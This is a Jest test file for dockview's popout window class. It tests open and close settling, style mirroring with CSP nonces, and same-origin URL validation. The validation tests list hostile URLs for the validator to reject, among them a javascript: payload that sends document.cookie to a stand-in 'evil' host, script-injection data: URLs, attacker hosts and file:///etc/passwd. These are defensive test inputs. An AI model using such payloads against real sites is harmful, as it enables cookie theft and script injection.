import {
    PopoutWindow,
    assertSameOriginPopoutUrl,
    getPopoutUrlError,
} from '../popoutWindow';
import { PopoutStyleMirror } from '../popoutStyleMirror';

describe('PopoutWindow', () => {
    function makeFakeExternalWindow() {
        const externalDoc =
            document.implementation.createHTMLDocument('popout');
        const listeners: Record<string, EventListener[]> = {};

        let closed = false;

        const externalWindow: any = {
            document: externalDoc,
            get closed() {
                return closed;
            },
            close: jest.fn(() => {
                closed = true;
            }),
            addEventListener: (type: string, fn: EventListener) => {
                (listeners[type] ||= []).push(fn);
            },
            removeEventListener: jest.fn(),
            dispatchEvent: (event: Event) => {
                for (const fn of listeners[event.type] ?? []) {
                    fn(event);
                }
                return true;
            },
        };

        /**
         * The window goes away without its document running unload handlers, so
         * all the opener is left with is `closed`.
         */
        const simulateSilentClose = () => {
            closed = true;
        };

        const fireLoad = () => {
            for (const fn of listeners['load'] ?? []) {
                fn(new Event('load'));
            }
        };

        const fireUnload = () => {
            for (const fn of listeners['unload'] ?? []) {
                fn(new Event('unload'));
            }
        };

        return {
            externalWindow,
            externalDoc,
            fireLoad,
            fireUnload,
            simulateSilentClose,
        };
    }

    /**
     * `open()` resolves a container on the popout's `load` event, which a
     * window dismissed mid-load never fires. It must still settle: a caller
     * that awaits the open - `addPopoutGroup` holds its layout transaction
     * open until it resolves - would otherwise wait forever.
     */
    describe('open() always settles', () => {
        function openWindow(externalWindow: unknown) {
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);

            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
            });

            return { popout, openSpy };
        }

        /**
         * A popout window fires `unload` on its initial `about:blank` document
         * as it navigates to the configured url, *before* `load`. Measured in
         * Chromium: opening `/popout.html` and listening on the returned window
         * gives `["unload", "load"]` for a completely healthy popout. Treating
         * `unload` as "the window went away" would therefore send every popout
         * down the blocked-popup fallback.
         */
        test('an unload before load does not settle the open', async () => {
            const { externalWindow, fireLoad, fireUnload } =
                makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();

                let settled = false;
                void opened.then(() => {
                    settled = true;
                });

                fireUnload();
                await Promise.resolve();
                expect(settled).toBe(false);

                fireLoad();

                await expect(opened).resolves.not.toBeNull();
            } finally {
                openSpy.mockRestore();
                popout.dispose();
            }
        });

        test('resolves null when the window is closed before it loads', async () => {
            const { externalWindow } = makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                popout.close();

                await expect(opened).resolves.toBeNull();
            } finally {
                openSpy.mockRestore();
                popout.dispose();
            }
        });

        /**
         * A native shell tearing the webview down, or a browser discarding the
         * page, skips the document's unload handlers, so `beforeunload` never
         * arrives and the group would be left behind.
         */
        test('notices a window that closed without unloading', async () => {
            jest.useFakeTimers();
            const { externalWindow, fireLoad, simulateSilentClose } =
                makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                fireLoad();
                await opened;
                expect(popout.window).toBe(externalWindow);

                const closes: number[] = [];
                popout.onDidClose(() => closes.push(1));

                simulateSilentClose();
                expect(closes).toHaveLength(0);

                jest.advanceTimersByTime(1000);

                expect(closes).toHaveLength(1);
                expect(popout.window).toBeNull();
            } finally {
                openSpy.mockRestore();
                popout.dispose();
                jest.useRealTimers();
            }
        });

        test('stops polling for a close once the popout is closed', async () => {
            jest.useFakeTimers();
            const { externalWindow, fireLoad } = makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                fireLoad();
                await opened;

                popout.close();

                const closes: number[] = [];
                popout.onDidClose(() => closes.push(1));

                // `close()` above already set the window's `closed` flag; a
                // poller left running would fire close again on every tick.
                jest.advanceTimersByTime(5000);

                expect(closes).toHaveLength(0);
            } finally {
                openSpy.mockRestore();
                popout.dispose();
                jest.useRealTimers();
            }
        });

        /**
         * A host can answer `window.open` with a window in a separate JavaScript
         * context, where every access throws. It has to settle as a blocked
         * window so the caller's fallback returns the group to the grid.
         */
        test('an unscriptable window settles as a blocked one', async () => {
            const { externalWindow } = makeFakeExternalWindow();
            const warn = jest.spyOn(console, 'warn').mockImplementation();
            externalWindow.addEventListener = () => {
                throw new DOMException('blocked a frame', 'SecurityError');
            };

            const { popout, openSpy } = openWindow(externalWindow);

            try {
                await expect(popout.open()).resolves.toBeNull();
                expect(externalWindow.close).toHaveBeenCalled();
                expect(popout.window).toBeNull();
            } finally {
                openSpy.mockRestore();
                warn.mockRestore();
                popout.dispose();
            }
        });

        test('a document that cannot be reached after load settles as blocked', async () => {
            const { externalWindow, fireLoad } = makeFakeExternalWindow();
            const warn = jest.spyOn(console, 'warn').mockImplementation();
            Object.defineProperty(externalWindow, 'document', {
                get() {
                    throw new DOMException('blocked a frame', 'SecurityError');
                },
            });

            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                fireLoad();

                await expect(opened).resolves.toBeNull();
                expect(externalWindow.close).toHaveBeenCalled();
            } finally {
                openSpy.mockRestore();
                warn.mockRestore();
                popout.dispose();
            }
        });

        /**
         * A host may answer `close()` by running the document's unload handlers
         * there and then, re-entering through dockview's own `beforeunload`
         * listener. One close is one close.
         */
        test('a host that unloads the document inside close() still closes once', async () => {
            const { externalWindow, fireLoad } = makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                fireLoad();
                await opened;

                const willClose: number[] = [];
                const didClose: number[] = [];
                popout.onWillClose(() => willClose.push(1));
                popout.onDidClose(() => didClose.push(1));

                // the host runs the document's unload handlers as part of
                // closing the window, which reaches the `beforeunload` listener
                // dockview registered on the popout
                externalWindow.close.mockImplementation(() => {
                    externalWindow.dispatchEvent(new Event('beforeunload'));
                });

                popout.close();

                expect(willClose).toHaveLength(1);
                expect(didClose).toHaveLength(1);
            } finally {
                openSpy.mockRestore();
                popout.dispose();
            }
        });

        test('a load that arrives after the popout closed attaches nothing', async () => {
            const { externalWindow, externalDoc, fireLoad } =
                makeFakeExternalWindow();
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);
            const mirror = new PopoutStyleMirror();
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
                styleMirror: mirror,
            });

            try {
                const opened = popout.open();
                popout.close();
                fireLoad();

                expect(await opened).toBeNull();
                expect(externalDoc.body.childElementCount).toBe(0);
                expect(mirror.isObserving).toBe(false);
            } finally {
                mirror.dispose();
                popout.dispose();
                openSpy.mockRestore();
            }
        });

        test('a load that arrives first still wins over a later close', async () => {
            const { externalWindow, fireLoad } = makeFakeExternalWindow();
            const { popout, openSpy } = openWindow(externalWindow);

            try {
                const opened = popout.open();
                fireLoad();
                popout.close();

                await expect(opened).resolves.not.toBeNull();
            } finally {
                openSpy.mockRestore();
                popout.dispose();
            }
        });
    });

    test('a theme className of several classes reaches the popout container', async () => {
        const { externalWindow, fireLoad } = makeFakeExternalWindow();
        const openSpy = jest
            .spyOn(window, 'open')
            .mockReturnValue(externalWindow as Window);
        const popout = new PopoutWindow(
            'target-id',
            'dockview-spaced  dockview-theme-slate my-theme',
            { url: '/popout.html', top: 0, left: 0, width: 100, height: 100 }
        );
        try {
            const opened = popout.open();
            fireLoad();
            const container = await opened;
            expect(container?.classList).toContain('dockview-spaced');
            expect(container?.classList).toContain('dockview-theme-slate');
            expect(container?.classList).toContain('my-theme');
        } finally {
            openSpy.mockRestore();
            popout.dispose();
        }
    });

    // The component's per-window teardown hangs off `onDidClose`, so an
    // explicit `dispose()` must still fire the close events.
    describe('dispose()', () => {
        test('closes an open window, firing onWillClose and onDidClose once each, after which close() is a no-op', async () => {
            const { externalWindow, fireLoad } = makeFakeExternalWindow();
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);

            const order: string[] = [];
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
                onWillClose: (event) => {
                    order.push(`option:${event.id}`);
                    expect(event.window).toBe(externalWindow);
                },
            });

            try {
                const opened = popout.open();
                fireLoad();
                await opened;

                popout.onWillClose(() => order.push('willClose'));
                popout.onDidClose(() => order.push('didClose'));

                popout.dispose();

                expect(order).toEqual([
                    'willClose',
                    'option:target-id',
                    'didClose',
                ]);
                expect(externalWindow.close).toHaveBeenCalledTimes(1);
                expect(popout.window).toBeNull();
                expect(popout.isDisposed).toBe(true);

                // the window is gone, so a later close has nothing to do
                popout.close();
                popout.dispose();

                expect(order).toHaveLength(3);
                expect(externalWindow.close).toHaveBeenCalledTimes(1);
            } finally {
                openSpy.mockRestore();
            }
        });

        test('a window that was never opened disposes without firing close events', () => {
            const onWillClose = jest.fn();
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
                onWillClose,
            });

            const willClose = jest.fn();
            const didClose = jest.fn();
            popout.onWillClose(willClose);
            popout.onDidClose(didClose);

            popout.dispose();

            expect(willClose).not.toHaveBeenCalled();
            expect(didClose).not.toHaveBeenCalled();
            expect(onWillClose).not.toHaveBeenCalled();
            expect(popout.isDisposed).toBe(true);
        });
    });

    describe('styles', () => {
        const added: Node[] = [];

        function addStyle(cssText: string, parent: Node = document.head) {
            const style = document.createElement('style');
            style.textContent = cssText;
            parent.appendChild(style);
            added.push(style);
            return style;
        }

        function shadowRootIn(parent: Node): ShadowRoot {
            const host = document.createElement('div');
            parent.appendChild(host);
            if (parent === document.body) {
                added.push(host);
            }
            return host.attachShadow({ mode: 'open' });
        }

        /** Opens a popout whose styles come from a mirror with `options`. */
        async function open(
            options: ConstructorParameters<typeof PopoutStyleMirror>[0] = {}
        ) {
            const { externalWindow, externalDoc, fireLoad } =
                makeFakeExternalWindow();
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);
            const mirror = new PopoutStyleMirror(options);
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
                styleMirror: mirror,
            });
            const opened = popout.open();
            fireLoad();
            await opened;
            openSpy.mockRestore();

            const styles = () =>
                Array.from(externalDoc.head.querySelectorAll('style'));
            return {
                externalDoc,
                mirror,
                popout,
                styles,
                texts: () => styles().map((el) => el.textContent),
            };
        }

        afterEach(() => {
            for (const node of added.splice(0)) {
                node.parentNode?.removeChild(node);
            }
        });

        test('copies the page styles with the nonce, and detaches on close', async () => {
            addStyle('.dv { color: red; }');
            const { mirror, popout, styles } = await open({
                nonce: 'popout-nonce-123',
            });

            expect(styles()).toHaveLength(1);
            expect(styles()[0].getAttribute('nonce')).toBe('popout-nonce-123');
            expect(mirror.isObserving).toBe(true);

            popout.dispose();
            expect(mirror.isObserving).toBe(false);
        });

        test('without a style mirror the popout gets no styles', async () => {
            addStyle('.dv { color: red; }');
            const { externalWindow, externalDoc, fireLoad } =
                makeFakeExternalWindow();
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
            });
            const opened = popout.open();
            fireLoad();
            await opened;
            openSpy.mockRestore();

            expect(externalDoc.head.querySelectorAll('style')).toHaveLength(0);
            popout.dispose();
        });

        test('copies the styles of a shadow-root style root', async () => {
            const shadowRoot = shadowRootIn(document.body);
            addStyle('.from-shadow-style { color: red; }', shadowRoot);
            const { popout, styles, texts } = await open({
                nonce: 'shadow-nonce',
                styleRoot: () => shadowRoot,
            });

            expect(texts()).toContain('.from-shadow-style { color: red; }');
            expect(styles().map((s) => s.getAttribute('nonce'))).toEqual([
                'shadow-nonce',
            ]);
            popout.dispose();
        });

        test('copies the styles of every shadow root the dock sits under', async () => {
            const outerRoot = shadowRootIn(document.body);
            const innerRoot = shadowRootIn(outerRoot);
            addStyle('.from-outer { color: green; }', outerRoot);
            addStyle('.from-inner { color: red; }', innerRoot);
            const { popout, texts } = await open({
                styleRoot: () => innerRoot,
            });

            expect(texts()).toContain('.from-inner { color: red; }');
            expect(texts()).toContain('.from-outer { color: green; }');
            popout.dispose();
        });

        test('copies the parent document\u2019s adopted stylesheets', async () => {
            // A build that ships its CSS as constructed sheets has no
            // <style> or <link> at all.
            Object.defineProperty(document, 'adoptedStyleSheets', {
                value: [
                    {
                        cssRules: [
                            { cssText: '.from-doc-adopted { color: teal; }' },
                        ],
                    },
                ],
                configurable: true,
            });
            try {
                const { popout, texts } = await open();
                expect(texts()).toEqual(['.from-doc-adopted { color: teal; }']);
                popout.dispose();
            } finally {
                delete (document as { adoptedStyleSheets?: unknown })
                    .adoptedStyleSheets;
            }
        });

        test('a style root that is the document is copied once', async () => {
            addStyle('.dv { color: red; }');
            const { popout, texts } = await open({
                styleRoot: () => document,
            });

            expect(texts().filter((t) => t?.includes('.dv'))).toHaveLength(1);
            popout.dispose();
        });

        test('resolves a nonce function against the popout document', async () => {
            addStyle('.dv { color: red; }');
            const nonce = jest.fn(
                (doc: Document) =>
                    doc
                        .querySelector<HTMLMetaElement>(
                            'meta[name="csp-nonce"]'
                        )
                        ?.getAttribute('content') ?? undefined
            );
            const { externalWindow, externalDoc, fireLoad } =
                makeFakeExternalWindow();
            const meta = externalDoc.createElement('meta');
            meta.setAttribute('name', 'csp-nonce');
            meta.setAttribute('content', 'from-popout-meta');
            externalDoc.head.appendChild(meta);
            const openSpy = jest
                .spyOn(window, 'open')
                .mockReturnValue(externalWindow as Window);
            const popout = new PopoutWindow('target-id', 'dv-test-class', {
                url: '/popout.html',
                top: 0,
                left: 0,
                width: 100,
                height: 100,
                styleMirror: new PopoutStyleMirror({ nonce }),
            });
            const opened = popout.open();
            fireLoad();
            await opened;
            openSpy.mockRestore();

            expect(nonce).toHaveBeenCalledWith(externalDoc);
            const styles = externalDoc.head.querySelectorAll('style');
            expect(styles).toHaveLength(1);
            expect(styles[0].getAttribute('nonce')).toBe('from-popout-meta');
            popout.dispose();
        });

        test('sets no nonce attribute without a nonce option', async () => {
            addStyle('.dv { color: red; }');
            const { popout, styles } = await open();

            expect(styles()).toHaveLength(1);
            expect(styles()[0].hasAttribute('nonce')).toBe(false);
            popout.dispose();
        });
    });
});

describe('assertSameOriginPopoutUrl', () => {
    // jsdom defaults window.location.href to 'http://localhost/'

    describe('accepts same-origin URLs', () => {
        test.each([
            '/popout.html',
            './popout.html',
            'popout.html',
            '/path/to/popout.html?a=1#fragment',
            'http://localhost/popout.html',
            'http://localhost/',
        ])('accepts %s', (url) => {
            expect(() => assertSameOriginPopoutUrl(url)).not.toThrow();
        });
    });

    describe('rejects unsafe URLs', () => {
        test.each([
            // The main case: a javascript: URL would execute in a context the
            // browser still associates with the opener.
            ['javascript:alert(1)'],
            ["javascript:fetch('https://evil/?c='+document.cookie)"],
            // Data and blob URLs can carry arbitrary HTML/JS.
            ['data:text/html,<script>alert(1)</script>'],
            ['blob:http://localhost/abc-123'],
            // Legacy script protocol.
            ['vbscript:msgbox(1)'],
            // Cross-origin: different host, different port, different scheme.
            ['https://evil.com/popout.html'],
            ['http://attacker.example/popout.html'],
            ['http://localhost:8080/popout.html'],
            ['https://localhost/popout.html'],
            // file: protocol.
            ['file:///etc/passwd'],
        ])('rejects %s', (url) => {
            expect(() => assertSameOriginPopoutUrl(url)).toThrow(
                /dockview: popout URL/
            );
        });
    });
});

describe('getPopoutUrlError on a custom app scheme', () => {
    // A packaged desktop webview serves the app from its own scheme (Tauri on
    // macOS and Linux: `tauri://localhost`). The URL spec gives such schemes
    // an opaque origin, so `origin` comparison cannot tell same-app from
    // cross-app; scheme + host can.
    const page = {
        href: 'tauri://localhost/index.html',
        protocol: 'tauri:',
        host: 'localhost',
    };

    test.each([
        '/popout.html',
        'popout.html',
        'tauri://localhost/popout.html',
        'tauri://localhost/nested/popout.html?x=1#y',
    ])('accepts %s', (url) => {
        expect(getPopoutUrlError(url, page)).toBeUndefined();
    });

    test.each([
        // a different app, or a different scheme, is another origin
        ['tauri://other-app/popout.html'],
        ['http://localhost/popout.html'],
        ['https://localhost/popout.html'],
        // the unsafe schemes stay refused whatever the page's scheme is
        ['javascript:alert(1)'],
        ['data:text/html,<script>alert(1)</script>'],
        ['blob:tauri://localhost/abc-123'],
        ['vbscript:msgbox(1)'],
        ['file:///etc/passwd'],
    ])('rejects %s', (url) => {
        expect(getPopoutUrlError(url, page)).toBeInstanceOf(Error);
    });

    test('a file: page still cannot pop out file: URLs', () => {
        const filePage = {
            href: 'file:///app/index.html',
            protocol: 'file:',
            host: '',
        };
        expect(getPopoutUrlError('/popout.html', filePage)).toBeInstanceOf(
            Error
        );
    });
});
